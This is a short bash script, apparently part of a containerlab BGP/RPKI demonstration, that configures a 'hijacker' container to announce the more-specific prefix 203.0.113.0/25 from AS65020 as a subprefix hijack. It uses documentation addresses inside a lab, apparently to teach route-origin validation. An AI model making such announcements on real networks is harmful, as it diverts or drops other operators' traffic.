#!/usr/bin/env bash
set -euo pipefail
echo "[demo] Enabling subprefix hijack 203.0.113.0/25 from AS65020..."
docker exec clab-bgp-rpki-hijacker vtysh -c 'configure terminal' \
  -c 'router bgp 65020' \
  -c 'address-family ipv4 unicast' \
  -c 'network 203.0.113.0/25' \
  -c 'end' \
  -c 'write memory'
echo "[demo] Hijack announcement is ON."
